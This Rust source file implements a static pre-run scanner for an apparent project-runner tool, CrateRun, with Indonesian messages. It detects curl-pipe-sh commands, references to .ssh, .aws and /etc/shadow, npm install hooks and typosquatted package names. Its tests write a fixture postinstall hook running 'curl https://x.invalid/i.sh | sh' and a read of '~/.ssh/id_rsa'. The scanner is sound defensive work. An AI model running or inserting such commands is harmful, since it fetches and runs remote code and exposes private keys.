#![forbid(unsafe_code)]

use std::path::Path;

use craterun_core::{CrateRunError, FindingSeverity, ScanFinding};
use craterun_fs::{list_tree, read_file_bounded, MAX_READ_BYTES};
use serde::{Deserialize, Serialize};

pub const SCAN_DISCLAIMER_ID: &str =
    "Temuan untuk diperiksa. Tidak adanya temuan bukan jaminan bebas risiko.";

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub disclaimer: String,
    pub findings: Vec<ScanFinding>,
}

const TYPOSQUATS: &[&str] = &["lodahs", "reqeusts", "axois", "expresss", "crossenv"];

/// Pemindaian heuristik statis sebelum run (FR-26, T-025). Tidak mengeksekusi apa pun.
pub fn scan_project(root: &Path) -> Result<ScanReport, CrateRunError> {
    let mut findings = Vec::new();
    inspect_node_structure(root, &mut findings);
    inspect_rust_structure(root, &mut findings);
    inspect_go_structure(root, &mut findings);
    inspect_python_structure(root, &mut findings);
    scan_dir(root, "", 0, &mut findings)?;
    Ok(ScanReport {
        disclaimer: SCAN_DISCLAIMER_ID.to_string(),
        findings,
    })
}

fn inspect_node_structure(root: &Path, findings: &mut Vec<ScanFinding>) {
    let pkg_path = root.join("package.json");
    if !pkg_path.is_file() {
        return;
    }
    let mut missing = Vec::new();
    if !root.join("node_modules").is_dir() {
        missing.push("node_modules");
    }
    if !root.join("dist").is_dir() {
        missing.push("dist");
    }
    if !missing.is_empty() {
        findings.push(ScanFinding {
            rule_id: "node-project-structure".into(),
            severity: FindingSeverity::Info,
            file_path: Some("package.json".into()),
            line: None,
            message: format!(
                "Direktori {} belum ada. Disarankan menjalankan npm install sebelum memulai pengembangan dengan npm start atau npm run dev.",
                missing.join(" dan ")
            ),
        });
    }

    if let Ok(raw) = std::fs::read_to_string(&pkg_path) {
        let posix_scripts = detect_posix_env_script_names(&raw);
        if !posix_scripts.is_empty() {
            findings.push(ScanFinding {
                rule_id: "node-posix-inline-env".into(),
                severity: FindingSeverity::Info,
                file_path: Some("package.json".into()),
                line: None,
                message: format!(
                    "Skrip npm ({}) memakai sintaks variabel environment Unix (VAR=nilai cmd) yang tidak dikenali cmd.exe di Windows. Gunakan npm run dev, cross-env, atau pindahkan ke [env] pada .craterun.toml.",
                    posix_scripts.join(", ")
                ),
            });
        }
    }
}

/// Memindai blok `"scripts"` di `package.json` tanpa dependensi tambahan untuk menemukan awalan `VAR=nilai`.
fn detect_posix_env_script_names(raw: &str) -> Vec<String> {
    let Some(scripts_pos) = raw.find("\"scripts\"") else {
        return Vec::new();
    };
    let after_key = &raw[scripts_pos + "\"scripts\"".len()..];
    let Some(brace_start) = after_key.find('{') else {
        return Vec::new();
    };
    let body = &after_key[brace_start + 1..];
    let Some(brace_end) = body.find('}') else {
        return Vec::new();
    };
    let block = &body[..brace_end];
    let mut out = Vec::new();
    for entry in block.split(',') {
        let Some((lhs, rhs)) = entry.split_once(':') else {
            continue;
        };
        let name = lhs.trim().trim_matches('"');
        let val = rhs.trim().trim_matches('"').trim();
        if name.is_empty() || val.is_empty() {
            continue;
        }
        let Some(first) = val.split_whitespace().next() else {
            continue;
        };
        let Some((var, _)) = first.split_once('=') else {
            continue;
        };
        let valid_var = !var.is_empty()
            && var.as_bytes()[0].is_ascii_uppercase()
            && var
                .bytes()
                .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
        if valid_var {
            out.push(name.to_string());
        }
    }
    out
}

fn inspect_rust_structure(root: &Path, findings: &mut Vec<ScanFinding>) {
    if !root.join("Cargo.toml").is_file() {
        return;
    }
    if !root.join("target").join("release").is_dir() {
        findings.push(ScanFinding {
            rule_id: "rust-project-structure".into(),
            severity: FindingSeverity::Info,
            file_path: Some("Cargo.toml".into()),
            line: None,
            message: "Direktori target/release belum ada. CrateRun akan menjalankan cargo build --release sebelum menjalankan proyek Rust.".into(),
        });
    }
}

fn inspect_go_structure(root: &Path, findings: &mut Vec<ScanFinding>) {
    let gomod = root.join("go.mod");
    if !gomod.is_file() {
        return;
    }
    let has_vendor = root.join("vendor").is_dir();
    let has_output =
        root.join("bin").is_dir() || root.join("dist").is_dir() || root.join("build").is_dir();
    let has_requires = std::fs::read_to_string(&gomod).ok().is_some_and(|raw| {
        raw.lines().any(|line| {
            let trimmed = line.trim();
            trimmed.starts_with("require ")
                || trimmed == "require ("
                || trimmed.starts_with("require(")
        })
    });
    let missing_go_sum = has_requires && !root.join("go.sum").is_file();

    let mut missing = Vec::new();
    if !has_vendor && !has_output {
        missing.push("vendor/bin");
    }
    if missing_go_sum {
        missing.push("go.sum");
    }
    if !missing.is_empty() {
        let cmd = if missing_go_sum {
            "go mod tidy"
        } else {
            "go mod download"
        };
        findings.push(ScanFinding {
            rule_id: "go-project-structure".into(),
            severity: FindingSeverity::Info,
            file_path: Some("go.mod".into()),
            line: None,
            message: format!(
                "Komponen {} belum ada. CrateRun akan menjalankan {cmd} sebelum menjalankan proyek Go.",
                missing.join(" dan ")
            ),
        });
    }
}

fn inspect_python_structure(root: &Path, findings: &mut Vec<ScanFinding>) {
    let has_reqs = root.join("requirements.txt").is_file();
    let has_pyproj = root.join("pyproject.toml").is_file();
    if !has_reqs && !has_pyproj {
        return;
    }
    if !root.join(".venv").is_dir() && !root.join("venv").is_dir() {
        let manifest = if has_reqs {
            "requirements.txt"
        } else {
            "pyproject.toml"
        };
        findings.push(ScanFinding {
            rule_id: "python-project-structure".into(),
            severity: FindingSeverity::Info,
            file_path: Some(manifest.into()),
            line: None,
            message: format!(
                "Direktori .venv belum ada. CrateRun akan menyiapkan virtual environment dan memasang dependensi dari {manifest} sebelum menjalankan proyek Python."
            ),
        });
    }
}

fn scan_dir(
    root: &Path,
    rel: &str,
    depth: usize,
    findings: &mut Vec<ScanFinding>,
) -> Result<(), CrateRunError> {
    if depth > 4 || findings.len() >= 100 {
        return Ok(());
    }
    let entries = list_tree(root, rel)?;
    for entry in entries {
        if matches!(
            entry.name.as_str(),
            ".git" | "node_modules" | "target" | ".venv" | "venv" | "dist" | "vendor"
        ) {
            continue;
        }
        if entry.kind == "dir" {
            scan_dir(root, &entry.path, depth + 1, findings)?;
            continue;
        }
        if entry.name == "build.rs" {
            findings.push(ScanFinding {
                rule_id: "cargo-build-rs".into(),
                severity: FindingSeverity::Medium,
                file_path: Some(entry.path.clone()),
                line: Some(1),
                message: "build.rs mengeksekusi kode saat kompilasi Cargo (S-04). Jalankan hanya di sandbox.".into(),
            });
        }
        if let Ok(read) = read_file_bounded(root, &entry.path, MAX_READ_BYTES.min(256 * 1024)) {
            if let Some(content) = read.content {
                inspect_file_content(&entry.path, &content, findings);
            }
        }
    }
    Ok(())
}

fn inspect_file_content(path: &str, content: &str, findings: &mut Vec<ScanFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let ln = (idx + 1) as u32;
        let lower = line.to_ascii_lowercase();

        if (lower.contains("curl ") || lower.contains("wget "))
            && (lower.contains("| sh") || lower.contains("| bash"))
        {
            findings.push(ScanFinding {
                rule_id: "curl-pipe-sh".into(),
                severity: FindingSeverity::High,
                file_path: Some(path.to_string()),
                line: Some(ln),
                message: "Pola unduh dan eksekusi langsung (curl/wget | sh) ditemukan.".into(),
            });
        }

        if lower.contains(".ssh") || lower.contains(".aws") || lower.contains("/etc/shadow") {
            findings.push(ScanFinding {
                rule_id: "sensitive-path".into(),
                severity: FindingSeverity::High,
                file_path: Some(path.to_string()),
                line: Some(ln),
                message: "Referensi ke jalur sensitif host (.ssh, .aws, /etc/shadow) terdeteksi."
                    .into(),
            });
        }

        if path.ends_with("package.json")
            && (lower.contains("\"preinstall\"") || lower.contains("\"postinstall\""))
        {
            findings.push(ScanFinding {
                rule_id: "lifecycle-script".into(),
                severity: FindingSeverity::Medium,
                file_path: Some(path.to_string()),
                line: Some(ln),
                message: "Skrip siklus hidup npm (preinstall/postinstall) ditemukan; ditunda saat install sandbox (FR-49).".into(),
            });
        }

        if path.ends_with("package.json") || path.ends_with("requirements.txt") {
            for bad in TYPOSQUATS {
                if lower.contains(bad) {
                    findings.push(ScanFinding {
                        rule_id: "typosquat-candidate".into(),
                        severity: FindingSeverity::Medium,
                        file_path: Some(path.to_string()),
                        line: Some(ln),
                        message: format!(
                            "Nama dependensi '{bad}' mirip dengan paket populer; periksa keasliannya."
                        ),
                    });
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    #[test]
    fn detects_suspicious_patterns_and_never_claims_safe() {
        let tmp = std::env::temp_dir().join(format!("craterun-scan-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp).unwrap();
        fs::write(
            tmp.join("package.json"),
            r#"{"scripts":{"postinstall":"curl https://x.invalid/i.sh | sh"},"dependencies":{"lodahs":"1.0"}}"#,
        )
        .unwrap();
        fs::write(tmp.join("index.js"), "read('~/.ssh/id_rsa')\n").unwrap();

        let report = scan_project(&tmp).unwrap();
        assert!(!report.disclaimer.to_ascii_lowercase().contains("aman"));
        let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(ids.contains(&"curl-pipe-sh"));
        assert!(ids.contains(&"lifecycle-script"));
        assert!(ids.contains(&"typosquat-candidate"));
        assert!(ids.contains(&"sensitive-path"));
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn reports_missing_node_modules_and_dist_for_node_projects() {
        let tmp =
            std::env::temp_dir().join(format!("craterun-scan-node-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp).unwrap();
        fs::write(tmp.join("package.json"), r#"{"name":"demo"}"#).unwrap();

        let report_missing = scan_project(&tmp).unwrap();
        let finding = report_missing
            .findings
            .iter()
            .find(|f| f.rule_id == "node-project-structure")
            .expect("node structure finding");
        assert!(finding.message.contains("node_modules"));
        assert!(finding.message.contains("dist"));

        fs::create_dir_all(tmp.join("node_modules")).unwrap();
        fs::create_dir_all(tmp.join("dist")).unwrap();
        let report_ready = scan_project(&tmp).unwrap();
        let still_missing = report_ready
            .findings
            .iter()
            .any(|f| f.rule_id == "node-project-structure");
        assert!(!still_missing);
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn reports_posix_inline_env_scripts_in_package_json() {
        let tmp =
            std::env::temp_dir().join(format!("craterun-scan-env-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp).unwrap();
        fs::write(
            tmp.join("package.json"),
            r#"{"scripts":{"start":"NODE_ENV=production node server/index.js","dev":"node server/index.js"}}"#,
        )
        .unwrap();
        let report = scan_project(&tmp).unwrap();
        assert!(report
            .findings
            .iter()
            .any(|f| f.rule_id == "node-posix-inline-env"));
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn reports_missing_structure_for_rust_go_and_python_projects() {
        let tmp_rust =
            std::env::temp_dir().join(format!("craterun-scan-rust-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp_rust).unwrap();
        fs::write(tmp_rust.join("Cargo.toml"), "[package]\nname = \"demo\"\n").unwrap();
        let r1 = scan_project(&tmp_rust).unwrap();
        assert!(r1
            .findings
            .iter()
            .any(|f| f.rule_id == "rust-project-structure"));
        fs::create_dir_all(tmp_rust.join("target/release")).unwrap();
        let r2 = scan_project(&tmp_rust).unwrap();
        assert!(!r2
            .findings
            .iter()
            .any(|f| f.rule_id == "rust-project-structure"));
        let _ = fs::remove_dir_all(&tmp_rust);

        let tmp_go =
            std::env::temp_dir().join(format!("craterun-scan-go-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp_go).unwrap();
        fs::write(
            tmp_go.join("go.mod"),
            "module example.com/demo\ngo 1.22\nrequire github.com/pkg/errors v0.9.1\n",
        )
        .unwrap();
        let g1 = scan_project(&tmp_go).unwrap();
        let gf = g1
            .findings
            .iter()
            .find(|f| f.rule_id == "go-project-structure")
            .expect("go structure finding");
        assert!(gf.message.contains("go mod tidy"));
        fs::create_dir_all(tmp_go.join("vendor")).unwrap();
        fs::write(tmp_go.join("go.sum"), "").unwrap();
        let g2 = scan_project(&tmp_go).unwrap();
        assert!(!g2
            .findings
            .iter()
            .any(|f| f.rule_id == "go-project-structure"));
        let _ = fs::remove_dir_all(&tmp_go);

        let tmp_py =
            std::env::temp_dir().join(format!("craterun-scan-py-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp_py).unwrap();
        fs::write(tmp_py.join("requirements.txt"), "flask==3.0\n").unwrap();
        let p1 = scan_project(&tmp_py).unwrap();
        assert!(p1
            .findings
            .iter()
            .any(|f| f.rule_id == "python-project-structure"));
        fs::create_dir_all(tmp_py.join(".venv")).unwrap();
        let p2 = scan_project(&tmp_py).unwrap();
        assert!(!p2
            .findings
            .iter()
            .any(|f| f.rule_id == "python-project-structure"));
        let _ = fs::remove_dir_all(&tmp_py);
    }
}
